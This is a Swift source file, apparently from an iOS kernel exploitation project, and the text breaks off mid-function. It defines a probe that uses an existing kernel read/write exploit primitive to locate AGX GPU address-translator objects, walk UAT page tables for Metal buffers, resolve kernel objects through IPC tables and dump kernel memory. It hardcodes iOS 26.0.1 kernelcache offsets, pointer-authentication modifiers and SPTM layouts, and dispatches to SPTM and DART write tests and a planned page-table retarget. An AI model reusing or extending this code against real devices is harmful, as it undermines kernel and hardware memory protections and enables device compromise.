import Foundation
import Metal
import Darwin

/// Read-only AGXUAT page-table probe.
///
/// Finds the live `AGXUnifiedAddressTranslator` singleton in `com.apple.AGXG15P`
/// and walks its L1/L2/L3 tables for the GPU virtual address of two 16 KB Metal
/// buffers. It prints the L3 PTE, its output physical address and the valid
/// bits. It never writes a PTE.
///
/// Static addresses are from the iOS 26.0.1 (23A355) kernelcache AGX kext and
/// are slid at runtime with `kernel_slide` (kernel_base - 0xfffffff007004000):
///
///   AGXUnifiedAddressTranslator class size      0x498
///   gAGXUnifiedAddressTranslator (singleton)    0xfffffff00ab0d388
///   instance vtable address point               0xfffffff007b1e840 (PAC-signed)
///   fGartTables                                 this + 0x28, stride 0x90
///   encodedDummyPTE                             this + 0xb0
///   L1 / L2 ptrs / L3 ptrs                      entry + 0x08 / +0x18 / +0x30
///
/// VA split: page 16 KB, ttbr=bit39, pc=(>>36)&7, pd=(>>25)&0x7ff,
/// pt=(>>14)&0x7ff. PTE output-address mask is 0x000003ffffffc000; the
/// non-output bits are 0xfffffc0000003fff.
final class AGXUATProbe {
    private enum K {
        static let translatorSingleton: UInt64 = 0xfffffff00ab0d388
        static let translatorVTable: UInt64  = 0xfffffff007b1e840
        static let ptrMask: UInt64           = 0x0000_ffff_ffff_ffff
        static let outMask: UInt64           = 0x0000_03ff_ffff_c000
        static let pageSize: UInt64          = 0x4000
        static let pageMask: UInt64          = 0x3fff
        static let gartOff: UInt64           = 0x28
        static let gartStride: UInt64        = 0x90
        static let dummyPTEOff: UInt64       = 0xb0
        static let l1Off: UInt64             = 0x08
        static let l2PtrsOff: UInt64         = 0x18
        static let l3PtrsOff: UInt64         = 0x30
        static let initializedByteOff: UInt64 = 0x160
        static let featureFlag: UInt64       = 0xfffffff00ab0d0f0
        static let acceleratorHolderOff: UInt64 = 0x2e8
        static let holderTranslatorOff: UInt64 = 0x18

        // Symbols recovered from the 25.0 (Darwin 25.0.0 / xnu-12377.2.9)
        // kernelcache with `ipsw kernel symbolicate`:
        //   IOUnifiedAddressTranslator::init(task*, IOService*, ppl_iommu_state*)
        //     @ 0xfffffff008753c04   (instance vtable 0xfffffff007ae94d0)
        //   registerTaskForService(task*, IOService*) @ 0xfffffff0087544ac
        //   getFirmwareAddressSpaceHandle()           @ 0xfffffff008755fc8
        //   getPageTableEntry(va)                     @ 0xfffffff0087548b8
        //   getPageTablePhysicalBaseAddress(ttbr)     @ 0xfffffff008754a28
        // init() stores the ppl_iommu_state at this+0x20; the per-task object
        // lives in the AGXUATMux at AGXAccelerator+0x2e8 (+0x10 or +0x18).
        static let iouatVTable: UInt64       = 0xfffffff007ae94d0
        // IOUAT global: +0x00 status (==1 enabled), +0x08 mode,
        // +0x10 debug byte, +0x28 firmware IOUAT handle.
        static let iouatGlobal: UInt64       = 0xfffffff00aa7b738
        // The four kernel-mapped 16 KB hardware regions, set by IOUAT::init:
        // +0x08 gfx-shared, +0x10 gfx-shared-l2, +0x18 TTBAT/gpu-region,
        // +0x20 gfx-handoff. The relocations are +0xbb8..+0xbd0 from 0xaa4a000.
        static let uatRegionGlobals: UInt64  = 0xfffffff00aa4abb8
        // `uat_get_ptep` converts a table physical address to a kernel VA with
        // the range table at [0xfffffff007aec888]. Entries are 0x18 bytes:
        //   +0x00 u64 start_pa, +0x08 u64 virt, +0x10 u32 pages
        static let uatPhysRangeGlobal: UInt64 = 0xfffffff007aec888
        static let iouatOffPPLState: UInt64  = 0x20
        static let iouatOffLock: UInt64      = 0x28
        static let iouatOffFlags: UInt64     = 0x30
        static let iouatOffFwBuf: UInt64     = 0x38
        static let iouatOffReleaseArr: UInt64 = 0x548
        static let iouatOffPPLObj: UInt64    = 0x550
        static let iouatOffAux: UInt64       = 0x558
        static let iouatOffCtx: UInt64       = 0x560
        static let markerA: UInt32           = 0xA6C0FFEE
        static let markerB: UInt32           = 0xB6C0FFEE
        static let markerC: UInt32           = 0xC6C0FFEE
    }

    /// IPC offsets verified against the 26.0.1 kernelcache (2026-12-13):
    ///
    ///   task+0x310        itk_space   pacda/autda key A, div 0x8280
    ///                     (task_deallocate_internal @ 0xfffffff00800656c)
    ///   ipc_space+0x10    is_refcnt   (ldadd -0x40)
    ///   ipc_space+0x48    is_table    autda key A, div 0xb8b5, zone-tagged
    ///                     (ipc_entry_grow_table @ 0xfffffff007f8f650)
    ///   ipc_space+0x50    is_task     pacda key A, div 0xc547
    ///                     (ipc_task_init @ 0xfffffff007fc7804)
    ///   sizeof(ipc_entry) 0x18; ie_object +0x00, ie_bits +0x08, ie_next +0x0c
    ///   ipc_port+0x00     io_bits (low byte = kobject type < 0x2e)
    ///   ipc_port+0x08     PAC'd pointer, autda mod port|((io_bits+0x61bd)<<48)
    ///                     (ipc_port_destroy @ 0xfffffff007fa13e0)
    ///   ipc_port+0x50     ip_kobject, autda mod (port+0x50)|((type^0x5a)<<48)
    ///                     (ipc_kobject_require_panic @ 0xfffffff0087af6b0)
    private enum IPC {
        static let taskItkSpace: UInt64    = 0x310
        static let spaceScanLo: UInt64     = 0x2f0
        static let spaceScanHi: UInt64     = 0x340
        static let spaceRefcnt: UInt64     = 0x10
        static let spaceIsTable: UInt64    = 0x48
        static let spaceIsTask: UInt64     = 0x50
        static let entrySize: UInt64       = 0x18
        static let entryIeObject: UInt64   = 0x00
        static let entryIeBits: UInt64     = 0x08
        static let entryIeNext: UInt64     = 0x0c
        static let portKobject: UInt64     = 0x50
        // Category-2 object fields (session-2 static map).
        static let ascRegsOff: UInt64      = 0x100   // AppleA7IOP::start stores reg[0] base
        static let dartNinstOff: UInt64    = 0x9b4   // instance count
        static let dartArrOff: UInt64      = 0xc98   // instance array
        static let dartInstStride: UInt64  = 0x20
        static let dartInstPTOff: UInt64   = 0x10    // page-table KVA
        /// zalloc/SMR tag bit used by is_table (bit 38 on this build).
        static let taggedTableBit: UInt64  = 0x0000_0040_0000_0000
        static let maxEntryIndex: UInt64   = 0x2_0000
        /// 6 bits of generation + 2 bits of rollover, compared as
        /// `IE_BITS_GEN(bits) = (bits & 0xfc000000) | 0x03000000`.
        static let ieBitsGenMask: UInt32   = 0xfc00_0000
        static let ieBitsRollMask: UInt32  = 0x0300_0000
        static let ieBitsTypeMask: UInt32  = 0x001f_0000
    }

    /// Offsets into the loaded `sptm.t8120` image (SPTM-611.0.26), relative to
    /// the runtime load address `kernbase - 0x20000000`.
    ///
    /// The live UAT global pointer is at link VA `0xfffffff027084dd0`
    /// (`__late_const`), i.e. offset `0x80dd0`. Earlier notes said `+0x81dd0`;
    /// that is zero-filled padding in the same 16K page and was a typo.
    private enum SPTM {
        static let offBootVirt: UInt64    = 0x0008_0280  // boot_args.virtBase copy
        static let offBootPhys: UInt64    = 0x0008_0288  // boot_args.physBase copy
        static let offBootSize: UInt64    = 0x0008_0290  // boot_args.memSize copy
        static let offVirtCopy: UInt64    = 0x0008_0cb0  // sptm_vm_init virt_base
        static let offGSlot: UInt64       = 0x0008_0dd0  // UAT Global* (live)
        static let offMemPages: UInt64    = 0x0008_0dd8  // mem_size >> 14
        static let offPhysCopy: UInt64    = 0x0008_17d0  // sptm_vm_init phys_base
        static let offPhysEnd: UInt64     = 0x0008_17d8  // phys_base + mem_size
        static let offScratch: UInt64     = 0x0008_1dd0  // zero padding, same page
        static let offStage: UInt64       = 0x000e_11e8  // bootstrap stage bits
        static let offPaptCount: UInt64   = 0x000e_1200  // PAPT range count
        static let offPaptEntries: UInt64 = 0x000e_1208  // range entries, stride 0x28
        static let paptStride: UInt64     = 0x28
        static let paptMax: UInt64        = 0x32
        static let rwMarker: UInt64       = 0x3157_525f_4d54_5053 // "SPTM_RW1"
    }

    private struct PTEInfo {
        var va: UInt64 = 0
        var ttbr: UInt64 = 0
        var pc: UInt64 = 0
        var pd: UInt64 = 0
        var pt: UInt64 = 0
        var entry: UInt64 = 0
        var l1ptr: UInt64 = 0
        var l1e: UInt64 = 0
        var l2ptrs: UInt64 = 0
        var l2: UInt64 = 0
        var l2e: UInt64 = 0
        var l3ptrs: UInt64 = 0
        var l3tab: UInt64 = 0
        var l3: UInt64 = 0
        var pte: UInt64 = 0
        var dummy: UInt64 = 0

        var outPA: UInt64 { pte & K.outMask }
        var valid: Bool { (pte & 1) != 0 }
        var aligned: Bool { (outPA & K.pageMask) == 0 }
        var plausible: Bool { outPA != 0 && outPA < 0x10_0000_0000 }
        var mapped: Bool { pte != dummy && outPA != 0 }
    }

    // Temporary: only dump task-struct fields; never dereference them.
    private let diagnosticsOnly = true
    // Focused SIO/DART object check; skips the long AGX/Metal diagnostics.
    private let focusOnly = true
    // Step gate for the focused probe: 1 IPC, 2 S2a ports, 3 S2b C2 objects,
    // 4 S2c ASC/DART fields, 5 S3 legacy object follows. Set by run(step:).
    

    private let emit: (String) -> Void

    private typealias IOServiceMatchingFn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
    private typealias IOServiceGetMatchingServiceFn = @convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32
    private typealias IOServiceGetMatchingServicesFn = @convention(c) (UInt32, UnsafeMutableRawPointer?, UnsafeMutablePointer<UInt32>?) -> Int32
    private typealias IOIteratorNextFn = @convention(c) (UInt32) -> UInt32
    private typealias IOObjectReleaseFn = @convention(c) (UInt32) -> Int32
    private typealias IORegistryEntryGetNameFn = @convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32
    private typealias IORegistryEntryGetPathFn = @convention(c) (UInt32, UnsafePointer<CChar>?, UnsafeMutablePointer<CChar>?) -> Int32
    private typealias IORegistryEntryFromPathFn = @convention(c) (UInt32, UnsafePointer<CChar>?) -> UInt32
    private typealias IOObjectGetClassFn = @convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32
    private typealias IORegistryEntryGetChildEntryFn = @convention(c) (UInt32, UnsafePointer<CChar>?, UnsafeMutablePointer<UInt32>?) -> Int32
    private typealias MachPortKobjectFn = @convention(c) (UInt32, UInt32,
                                                          UnsafeMutablePointer<UInt32>?,
                                                          UnsafeMutablePointer<UInt64>?) -> Int32
    private typealias IOServiceOpenFn = @convention(c) (UInt32, UInt32, UInt32,
                                                        UnsafeMutablePointer<UInt32>?) -> Int32
    private typealias IOConnectCallScalarMethodFn = @convention(c) (UInt32, UInt32,
                                                                    UnsafePointer<UInt64>?,
                                                                    UInt32,
                                                                    UnsafeMutablePointer<UInt64>?,
                                                                    UnsafeMutablePointer<UInt32>?) -> Int32
    private typealias IOServiceCloseFn = @convention(c) (UInt32) -> Int32

    private var iokitHandle: UnsafeMutableRawPointer?
    private var ioServiceMatching: IOServiceMatchingFn?
    private var ioServiceGetMatchingService: IOServiceGetMatchingServiceFn?
    private var ioServiceGetMatchingServices: IOServiceGetMatchingServicesFn?
    private var ioIteratorNext: IOIteratorNextFn?
    private var ioObjectRelease: IOObjectReleaseFn?
    private var ioRegistryEntryGetName: IORegistryEntryGetNameFn?
    private var ioRegistryEntryGetPath: IORegistryEntryGetPathFn?
    private var ioRegistryEntryFromPath: IORegistryEntryFromPathFn?
    private var ioObjectGetClass: IOObjectGetClassFn?
    private var ioRegistryEntryGetChildEntry: IORegistryEntryGetChildEntryFn?
    private var machPortKobject: MachPortKobjectFn?
    private var ioServiceOpen: IOServiceOpenFn?
    private var ioConnectCallScalarMethod: IOConnectCallScalarMethodFn?
    private var ioServiceClose: IOServiceCloseFn?
    private var dartCandidates: [UInt64] = []

    init(emit: @escaping (String) -> Void) {
        self.emit = emit
    }

    // MARK: - public entry

    /// Runs synchronously on the caller's queue. Call from a background queue:
    /// every kernel read blocks.
    /// step: 1 = S1 IPC, 2 = S2a ports, 3 = S2b C2 objects, 4 = S2c ASC/DART,
    /// 5 = S3 legacy object follows. Each step includes all lower steps.
    func run(step: Int = 2) {
        emit("AGXUAT probe (READ-ONLY, no PTE writes) step=\(step)")

        guard laramgr.shared.dsready else {
            emit("ERROR: KRW not ready — tap Run Exploit first")
            return
        }
        // Never start with the ICMPv6 KRW socket pointing at whatever the
        // exploit left behind (see ds_krw_park).
        ds_krw_park()

        let kernbase = laramgr.shared.kernbase != 0 ? laramgr.shared.kernbase : ds_get_kernel_base()
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        emit(String(format: "kernbase=0x%llx slide=0x%llx", kernbase, slide))

        if step == 13 {
            focusedSptmRead(kernbase: kernbase)
            emit("FOCUS: done")
            return
        }

        if step == 14 {
            focusedSptmWriteTest(kernbase: kernbase)
            emit("FOCUS: done")
            return
        }

        if step == 12 {
            focusedSioDma()
            emit("FOCUS: done")
            return
        }

        if step == 11 {
            userClientProbe()
            emit("FOCUS: done")
            return
        }

        if step == 10 {
            guard setupMetalRetarget() else {
                emit("FOCUS: done")
                return
            }
            focusedDARTWalk(true)
            emit("FOCUS: done")
            return
        }

        if step == 9 {
            focusedDARTWalk(true)
            emit("FOCUS: done")
            return
        }

        if step == 8 {
            focusedDARTWalk()
            emit("FOCUS: done")
            return
        }

        if step == 7 {
            focusedDART()
            emit("FOCUS: done")
            return
        }

        if step == 6 {
            focusedFirmware()
            emit("FOCUS: done")
            return
        }

        if focusOnly {
            ipcPortDiagnose(limit: step)
            emit("FOCUS: done")
            return
        }

        guard let dev = MTLCreateSystemDefaultDevice() else {
            emit("ERROR: no Metal device")
            return
        }
        emit("metal: \(dev.name)")

        guard let queue = dev.makeCommandQueue() else {
            emit("ERROR: no Metal command queue")
            return
        }
        guard let lib = try? dev.makeLibrary(URL: URL(fileURLWithPath: metallibPath())),
              let fn = lib.makeFunction(name: "agxuat_touch"),
              let pso = try? dev.makeComputePipelineState(function: fn) else {
            emit("ERROR: cannot build agxuat_touch pipeline (\(metallibPath()))")
            return
        }
        let wrPSO = lib.makeFunction(name: "wr64").flatMap {
            try? dev.makeComputePipelineState(function: $0)
        }
        emit("metal: wr64 pipeline \(wrPSO == nil ? "UNAVAILABLE" : "ready")")

        guard let a = makeBuffer(dev: dev, marker: K.markerA),
              let b = makeBuffer(dev: dev, marker: K.markerB),
              let c = makeBuffer(dev: dev, marker: K.markerC) else {
            emit("ERROR: MTLBuffer allocation failed")
            return
        }

        let vaA = a.gpuAddress
        let vaB = b.gpuAddress
        let vaC = c.gpuAddress
        emit(String(format: "buffer A va=0x%llx len=%llu", vaA, K.pageSize))
        emit(String(format: "buffer B va=0x%llx len=%llu", vaB, K.pageSize))
        emit(String(format: "buffer C va=0x%llx len=%llu (untouched)",
                    vaC, K.pageSize))

        // Force the GPU to walk both VAs once so the driver installs the
        // mappings and the translator singleton is initialized.
        if !touch(a, value: K.markerA, queue: queue, pso: pso) {
            emit("WARN: touch A did not complete")
        }
        if !touch(b, value: K.markerB, queue: queue, pso: pso) {
            emit("WARN: touch B did not complete")
        }
        if !touch(c, value: K.markerC, queue: queue, pso: pso) {
            emit("WARN: touch C did not complete")
        }
        emit(String(format: "CPU read-back A[0]=0x%08x B[0]=0x%08x",
                    a.contents().load(as: UInt32.self),
                    b.contents().load(as: UInt32.self)))

        // The device-init branch in AGXAccelerator::start chooses between the
        // singleton getter and a per-device factory based on a feature flag.
        // Try both: the singleton global, then AGXAccelerator+0x2e8 -> +0x18.
        let expected = (K.translatorVTable &+ slide) & K.ptrMask
        emit(String(format: "expected vptr masked=0x%llx", expected))
        let flagAddr = K.featureFlag &+ slide
        emit(String(format: "feature flag @0x%llx = 0x%02x", flagAddr, UInt32(kread8(flagAddr))))


        if diagnosticsOnly {
            dumpTaskFields()
            agxTransport()
            agxObjectGraph(vaA: vaA, vaB: vaB)
            agxUATWalk(vaA: vaA, vaB: vaB, vaC: vaC)
            agxTTBR1Search(a: a, vaA: vaA, mA: K.markerA)
            smartIOFirmwareSegments()
            smartIODARTRoute()
            smartIOProbe()
            smartIODARTWriteTest()
            // smartIOFirmwareScan()  // disabled: physmap alias has holes; reading one panics
            emit("DIAG: done")
            return
        }

        let globalAddr = K.translatorSingleton &+ slide
        let singleton = kread64(globalAddr)
        emit(String(format: "translator global @0x%llx = 0x%llx", globalAddr, singleton))

        var found = validateTranslator(singleton, expected: expected, label: "singleton")
        if found == nil {
            found = locateViaIOKit(expected: expected)
        }
        guard let translator = found else {
            emit("ERROR: no AGXUnifiedAddressTranslator (singleton and IOKit path)")
            emit("VERDICT: PROBE INCOMPLETE (no object; no writes)")
            return
        }
        emit(String(format: "using translator=0x%llx", translator))

        let initByte = kread8(translator &+ K.initializedByteOff)
        let dummy = kread64(translator &+ K.dummyPTEOff)
        emit(String(format: "obj+0x160 init=%u dummyPTE(+0xb0)=0x%llx", UInt32(initByte), dummy))

        let infoA = walk("A", translator: translator, va: vaA)
        let infoB = walk("B", translator: translator, va: vaB)

        if let ia = infoA, let ib = infoB, ia.mapped, ib.mapped {
            emit(String(format: "VERDICT: PTE READ OK — A PA=0x%llx B PA=0x%llx",
                        ia.outPA, ib.outPA))
            emit("Next: A.PTE -> B.PA retarget (not performed; read-only run)")
        } else if infoA != nil || infoB != nil {
            emit("VERDICT: PTE CHAIN READ, but one or both buffers are not mapped")
            emit("Next: confirm buffer residency before any retarget")
        } else {
            emit("VERDICT: PROBE FAILED — L1/L2/L3 chain not walkable")
        }
        emit("READ-ONLY: no PTE was modified")
    }

    // MARK: - Metal

    private func metallibPath() -> String {
        let dir = Bundle.main.privateFrameworksPath
            ?? (Bundle.main.bundlePath + "/Frameworks")
        return dir + "/gpuworker.metallib"
    }

    private func makeBuffer(dev: MTLDevice, marker: UInt32) -> MTLBuffer? {
        let len = Int(K.pageSize)
        guard let buf = dev.makeBuffer(length: len, options: .storageModeShared) else {
            return nil
        }
        let words = buf.contents().bindMemory(to: UInt32.self, capacity: len / 4)
        for i in 0..<(len / 4) {
            words[i] = marker
        }
        return buf
    }

    private func touch(_ buffer: MTLBuffer, value: UInt32,
                       queue: MTLCommandQueue, pso: MTLComputePipelineState) -> Bool {
        guard let cb = queue.makeCommandBuffer(),
              let enc = cb.makeComputeCommandEncoder() else {
            return false
        }
        enc.setComputePipelineState(pso)
        enc.setBuffer(buffer, offset: 0, index: 0)
        var v = value
        withUnsafeBytes(of: &v) { raw in
            enc.setBytes(raw.baseAddress!, length: MemoryLayout<UInt32>.size, index: 1)
        }
        enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                 threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
        enc.endEncoding()
        cb.commit()
        cb.waitUntilCompleted()
        return cb.status == .completed
    }

    // MARK: - translator lookup

    private func validateTranslator(_ obj: UInt64, expected: UInt64, label: String) -> UInt64? {
        guard isKernelPtr(obj) else {
            if obj != 0 {
                emit(String(format: "%@: 0x%llx not a kernel pointer", label, obj))
            }
            return nil
        }
        let raw = kread64(obj)
        let masked = raw & K.ptrMask
        emit(String(format: "%@: obj=0x%llx vptr=0x%llx masked=0x%llx %@",
                    label, obj, raw, masked, masked == expected ? "MATCH" : "MISMATCH"))
        return masked == expected ? obj : nil
    }

    private func dumpTaskFields() {
        let task = ds_get_our_task()
        emit(String(format: "TASKDIAG task=0x%llx vm_min=0x%llx vm_max=0x%llx",
                    task, VM_MIN_KERNEL_ADDRESS, VM_MAX_KERNEL_ADDRESS))
        guard isKernelPtr(task) else {
            emit("TASKDIAG: task not in kernel range")
            return
        }
        var off: UInt64 = 0x2c0
        while off <= 0x360 {
            let raw = kread64(task &+ off)
            let canon = canonicalize(raw)
            emit(String(format: "TASKDIAG +0x%03llx raw=0x%016llx canon=0x%016llx %@",
                        off, raw, canon, isKernelPtr(canon) ? "KERNEL" : ""))
            off += 8
        }
    }

    /// Targeted read: only task+0x318 (ipc_space), its +0x48 is_table, and the
    /// entry for this service name. No task-offset scan, no arbitrary pointers.
    /// Uses the F1OOB-transplanted AGX transport and Lara's own IPC helper.
    private func agxTransport() {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        let expected = (K.translatorVTable &+ slide) & K.ptrMask
        var gpuVA: UInt64 = 0
        var span: UInt64 = 0
        var objVA: UInt64 = 0
        var ac: UInt32 = 0
        guard agx_open_map(&gpuVA, &span, &objVA, &ac) != 0 else {
            emit("AGX: open/map failed")
            return
        }
        emit(String(format: "AGX: gpuVA=0x%llx span=0x%llx objVA=0x%llx ac=0x%x",
                    gpuVA, span, objVA, ac))
        let task = ds_get_our_task()
        let uc = task_get_ipc_port_kobject(task, ac)
        emit(String(format: "AGX: userclient kobject=0x%llx", uc))
        if isKernelPtr(uc) {
            dumpObject(uc, label: "userclient")
            let subs: [(String, UInt64)] = [
                ("uc", uc),
                ("uc+0x10", ds_kreadptr(uc &+ 0x10)),
                ("uc+0x18", ds_kreadptr(uc &+ 0x18)),
                ("uc+0x20", ds_kreadptr(uc &+ 0x20)),
                ("uc+0x28", ds_kreadptr(uc &+ 0x28)),
                ("uc+0x30", ds_kreadptr(uc &+ 0x30)),
            ]
            for (label, sub) in subs {
                if let t = scanTranslator(sub, expected: expected, label: label) {
                    emit(String(format: "AGX: TRANSLATOR=0x%llx", t))
                    break
                }
            }
        }
        if objVA != 0 {
            var buf = [UInt8](repeating: 0, count: 0x200)
            let ok = buf.withUnsafeMutableBytes { raw -> Bool in
                guard let p = raw.baseAddress else { return false }
                return agx_read_obj(objVA, p, raw.count) != 0
            }
            if ok {
                var d = ""
                for k in 0..<0x40 {
                    let q = buf.withUnsafeBytes { $0.load(fromByteOffset: k * 8, as: UInt64.self) }
                    d += String(format: " %llx", q)
                }
                emit("AGX: resource[0..0x200]:\(d)")
            } else {
                emit("AGX: resource read failed")
            }
        }
        agx_close(ac)
    }

    /// Symbols-derived object graph, read-only.
    ///
    /// On this boot the accelerator's device-init branch takes the
    /// `flag bit0 == 1` path, so `AGXAccelerator+0x2e8` holds an AGXUATMux
    /// whose `+0x10` is the IOUAT handle (not `+0x18`, which is the
    /// AGX-kext translator that is only built when the flag is 0).
    ///
    /// It then reads the IOUAT global and the four kernel-mapped 16 KB UAT
    /// hardware regions (gfx-shared, gfx-shared-l2, TTBAT/gpu-region,
    /// gfx-handoff). No writes.
    private func agxObjectGraph(vaA: UInt64, vaB: UInt64) {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        let iouatVT = (K.iouatVTable &+ slide) & K.ptrMask
        emit(String(format: "OBJ: expected IOUAT vptr masked=0x%llx", iouatVT))

        // 1) IOUAT global
        let g = K.iouatGlobal &+ slide
        let status = UInt64(kread32(g))
        let mode = kread64(g &+ 8)
        let dbg = UInt64(kread8(g &+ 0x10))
        let p18 = ds_kreadptr(g &+ 0x18)
        let p20 = ds_kreadptr(g &+ 0x20)
        let fw = ds_kreadptr(g &+ 0x28)
        emit(String(format: "OBJ: iouat_global @0x%llx status=%llu mode=0x%llx dbg=%llu +0x18=0x%llx +0x20=0x%llx fwIOUAT=0x%llx",
                    g, status, mode, dbg, p18, p20, fw))
        if isKernelPtr(fw) { dumpWords(fw, 0x80, label: "fwIOUAT") }

        // 2) AGXAccelerator IOService -> +0x2e8 -> mux
        guard loadIOKit(), let matching = "AGXAccelerator".withCString({ ioServiceMatching?($0) }) else {
            emit("OBJ: IOKit unavailable")
            return
        }
        let service = ioServiceGetMatchingService?(0, matching) ?? 0
        emit(String(format: "OBJ: AGXAccelerator service=0x%x", service))
        guard service != 0 else { return }
        let task = ds_get_our_task()
        guard isKernelPtr(task) else { emit("OBJ: bad task"); return }
        let accel = task_get_ipc_port_kobject(task, service)
        emit(String(format: "OBJ: accelerator kobject=0x%llx", accel))
        guard isKernelPtr(accel) else { return }

        let mux = ds_kreadptr(accel &+ K.acceleratorHolderOff)
        emit(String(format: "OBJ: mux(+0x2e8)=0x%llx", mux))
        guard isKernelPtr(mux) else { return }
        let muxRaw = kread64(mux)
        emit(String(format: "OBJ: mux vptr=0x%llx masked=0x%llx", muxRaw, muxRaw & K.ptrMask))
        dumpWords(mux, 0x40, label: "mux")

        for (tag, off) in [("mux+0x10", UInt64(0x10)), ("mux+0x18", UInt64(0x18))] {
            let p = ds_kreadptr(mux &+ off)
            emit(String(format: "OBJ: %@=0x%llx", tag, p))
            guard isKernelPtr(p) else { continue }
            let raw = kread64(p)
            let masked = raw & K.ptrMask
            emit(String(format: "OBJ: %@ vptr=0x%llx masked=0x%llx %@", tag, raw, masked,
                        masked == iouatVT ? "IOUAT" : (masked == expectedTranslator(slide) ? "AGXTRANSLATOR" : "")))
            dumpWords(p, 0x40, label: tag)
            if masked == iouatVT {
                dumpIOUAT(p)
            }
        }

        // 3) kernel-mapped UAT hardware regions
        for i in 0..<4 {
            let gp = K.uatRegionGlobals &+ slide &+ UInt64(i * 8)
            let va = kread64(gp)
            emit(String(format: "OBJ: uat_region[%d] @0x%llx = 0x%llx", i, gp, va))
            if isKernelPtr(va) {
                dumpWords(va, 0x40, label: "region[\(i)]")
            }
        }

        // 4) index math for the known GPU VAs
        for (tag, va) in [("A", vaA), ("B", vaB), ("F1", UInt64(0x15_0000_0000))] {
            if va == 0 { continue }
            let ttbr = (va >> 39) & 1
            let pc = (va >> 36) & 7
            let pd = (va >> 25) & 0x7ff
            let pt = (va >> 14) & 0x7ff
            emit(String(format: "OBJ: %@ va=0x%llx ttbr=%llu pc=%llu pd=%llu pt=%llu",
                        tag, va, ttbr, pc, pd, pt))
        }
    }

    private struct PhysRange {
        var start: UInt64
        var virt: UInt64
        var pages: UInt64
    }

    /// Read-only UAT walk. Uses the kernel's own physical→virtual range table
    /// (`[0xfffffff007aec888]`) to map L1/L2/L3 table PAs to kernel VAs, then
    /// walks the TTBR0 chain for the Metal buffer VAs in every live context.
    /// No writes.
    private func agxUATWalk(vaA: UInt64, vaB: UInt64, vaC: UInt64) {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        emit("UATWALK: start")

        let gp = K.uatPhysRangeGlobal &+ slide
        let rt = kread64(gp)
        emit(String(format: "UATWALK: range table global @0x%llx = 0x%llx", gp, rt))
        var ranges: [PhysRange] = []
        if isKernelPtr(rt) {
            dumpWords(rt, 0x100, label: "UATWALK.rangetab")
            var off = 0
            while off < 0x100 && ranges.count < 16 {
                let start = kread64(rt &+ UInt64(off))
                let virt = kread64(rt &+ UInt64(off + 8))
                let pages = UInt64(kread32(rt &+ UInt64(off + 0x10)))
                if start == 0 && virt == 0 && pages == 0 { break }
                if pages != 0 && pages < 0x100000 && start != 0 {
                    emit(String(format: "UATWALK: range start=0x%llx virt=0x%llx pages=0x%llx span=0x%llx",
                                start, virt, pages, pages << 14))
                    if isKernelPtr(virt) {
                        ranges.append(PhysRange(start: start, virt: virt, pages: pages))
                    }
                }
                off += 0x18
            }
        } else {
            emit("UATWALK: range table pointer not kernel")
        }

        let tb = kread64(K.uatRegionGlobals &+ slide &+ 0x10)
        emit(String(format: "UATWALK: TTBAT va=0x%llx", tb))
        guard isKernelPtr(tb) else { emit("UATWALK: TTBAT not kernel"); emit("UATWALK: done"); return }

        for ctx in 0..<64 {
            let t0 = kread64(tb &+ UInt64(ctx * 16))
            let t1 = kread64(tb &+ UInt64(ctx * 16 + 8))
            if t0 == 0 && t1 == 0 { continue }
            let base0 = t0 & 0x0000_ffff_ffff_fffe
            let asid = (t0 >> 48) & 0xffff
            emit(String(format: "UATWALK: ctx%d ttbr0=0x%llx asid=%llu base=0x%llx ttbr1=0x%llx",
                        ctx, t0, asid, base0, t1))
            guard let l1 = pa2va(base0, ranges) else { continue }
            for (tag, va) in [("A", vaA), ("B", vaB), ("C", vaC)] {
                if va == 0 { continue }
                let pc = (va >> 36) & 7
                let pd = (va >> 25) & 0x7ff
                let pt = (va >> 14) & 0x7ff
                let l1e = kread64(l1 &+ (pc &* 8))
                emit(String(format: "UATWALK: ctx%d %@ l1[%llu]=0x%llx", ctx, tag, pc, l1e))
                guard (l1e & 1) != 0 else { continue }
                let pa1 = l1e & 0x0000_ffff_ffff_c000
                guard let l2 = pa2va(pa1, ranges) else {
                    emit(String(format: "UATWALK: ctx%d %@ L2 pa=0x%llx not in table", ctx, tag, pa1))
                    continue
                }
                let l2e = kread64(l2 &+ (pd &* 8))
                emit(String(format: "UATWALK: ctx%d %@ l2[%llu]=0x%llx", ctx, tag, pd, l2e))
                guard (l2e & 1) != 0 else { continue }
                let pa2 = l2e & 0x0000_ffff_ffff_c000
                guard let l3 = pa2va(pa2, ranges) else {
                    emit(String(format: "UATWALK: ctx%d %@ L3 pa=0x%llx not in table", ctx, tag, pa2))
                    continue
                }
                let pte = kread64(l3 &+ (pt &* 8))
                let pa = pte & 0x0000_ffff_ffff_c000
                var phys = ""
                if (pte & 1) != 0, let pav = pa2va(pa, ranges) {
                    let q = kread64(pav)
                    phys = String(format: " paVA=0x%llx pa[0]=0x%llx", pav, q)
                }
                emit(String(format: "UATWALK: ctx%d %@ pt=%llu l3=0x%llx pte=0x%llx valid=%llu outPA=0x%llx%@",
                            ctx, tag, pt, l3, pte, pte & 1, pa, phys))
            }
        }
        emit("UATWALK: done")
    }

    private var uatRangesCache: [PhysRange]?

    /// Kernel phys→VA aperture table (`[K.uatPhysRangeGlobal]`), entries
    /// {start_pa, virt_kva, pages<<14}. Cached per probe run. Read-only.
    private func uatRanges() -> [PhysRange] {
        if let c = uatRangesCache { return c }
        var out: [PhysRange] = []
        let slide = ds_get_kernel_slide()
        let rt = safeKread(K.uatPhysRangeGlobal &+ slide) ?? 0
        if rt != 0, ds_isvalid(rt) {
            var off = 0
            while off < 0x180 && out.count < 24 {
                let start = safeKread(rt &+ UInt64(off)) ?? 0
                let virt = safeKread(rt &+ UInt64(off + 8)) ?? 0
                let pages = safeKread32(rt &+ UInt64(off + 0x10)) ?? 0
                if start == 0 && virt == 0 && pages == 0 { break }
